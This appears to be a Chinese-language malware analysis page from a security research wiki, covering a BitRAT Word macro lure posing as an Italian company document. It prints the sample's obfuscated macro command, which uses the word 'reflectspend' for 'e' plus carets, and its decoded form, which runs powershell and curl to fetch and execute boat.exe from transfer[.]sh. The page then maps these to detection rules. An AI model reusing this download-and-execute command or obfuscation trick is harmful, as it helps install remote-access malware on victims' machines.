---
type: sample-analysis
title: "Windows 2023-09 BitRAT（首次入库商业远控家族）意大利语商业宏文档 Documento_Orslgroup_S.R.L.doc（用 reflectspend 替换字母 e 藏匿 curl transfer[.]sh/boat.exe 实样）"
track: "高危权限诱导"
platform: "Windows"
family: "BitRAT-TokenSubMacro-DOC"
sha256: "17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b"
sample_date: "2023-09-14"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip"
parent_page: "[事件] Remcos RAT 假发票tar.lz与DBatLoader绕过UAC关闭Defender远控案.md"
attack_surface: ["Windows-OLE2-Word-Macro", "Windows-Commercial-RAT"]
coercion_mechanisms: ["italian-company-srl-commercial-document-macro-lure"]
evasion_techniques: ["single-word-token-substitution-reflectspend-for-e", "caret-obfuscated-curl-transfersh-drop"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2023-09 BitRAT（首次入库商业远控家族）意大利语商业宏文档 Documento_Orslgroup_S.R.L.doc（用 reflectspend 替换字母 e 藏匿 curl transfer[.]sh/boat.exe 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`BitRAT-TokenSubMacro-DOC` | 关联事件页：[[[事件] Remcos RAT 假发票tar.lz与DBatLoader绕过UAC关闭Defender远控案]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b` |
| **归档 SHA-256（MalwareBazaar）** | `17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b` |
| **原始样本名 / 格式 / 体积** | `Documento_Orslgroup_S.R.L_09_2023.doc` / `doc` / `195,584` bytes |
| **捕获时间 / 家族标签** | `2023-09-14` / `BitRAT` |
| **本地解压样本路径（永久留存）** | [17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc) |
| **本地原始加密归档（永久留存）** | [17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip) |

## 2. 核心逆向发现与攻击手法剖析

补齐商业远控谱系的 **全库首例 `BitRAT`（集成 HVNC、摄像头/麦克风监控与挖矿/窃密模块）意大利语企业公文宏样本 `Documento_Orslgroup_S.R.L_09_2023.doc`**（195 KB OLE2）。逆向提取宏流发现作者采用极简却高效的“单英文词替换字母 `e`”混淆——将命令行里每个字母 `e` 全部替换为固定词 **`reflectspend`** 并混插脱字符 `^`（`cmd /c pow^reflectspendrs^hreflectspendll/W 01 c^u^rl htt^ps://transfreflectspendr[.]sh/greflectspendt/gj04sqKk7O/boat[.]reflectspend^xreflectsp`），运行期一次 `Replace(...,"reflectspend","e")` 即精准还原出通过合法临时网盘 `transfer[.]sh` 拉取执行 `boat.exe`（`BitRAT`）的完整命令！

### 实测字节级取证证据
- `reflectspend` 替换混淆还原铁证：`Document_Open` 流检出 `cmd /c pow^reflectspendrs^hreflectspendll/W 01 c^u^rl htt^ps://transfreflectspendr[.]sh/greflectspendt/gj04sqKk7O/boat[.]reflectspend^xreflectsp`（替换为 `e` 即 `powershell /W 01 curl hxxps://transfer[.]sh/get/gj04sqKk7O/boat[.]exe`）。

## 3. 端到端诱骗与执行链条

以意大利有限责任公司文档诱骗启用宏 -> `Document_Open` 替换还原 `curl` 命令从 `transfer.sh` 拉取 `boat.exe` -> 植入 `BitRAT` 远控窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 OLE2 宏含高频重复长词嵌入 `cmd /c pow^...` + `curl` 100% 静态判黑；`HSDR` 阻断 `WINWORD.EXE` 派生 `cmd.exe`/`powershell.exe` 通过 `curl` 下载并执行 `.exe`。
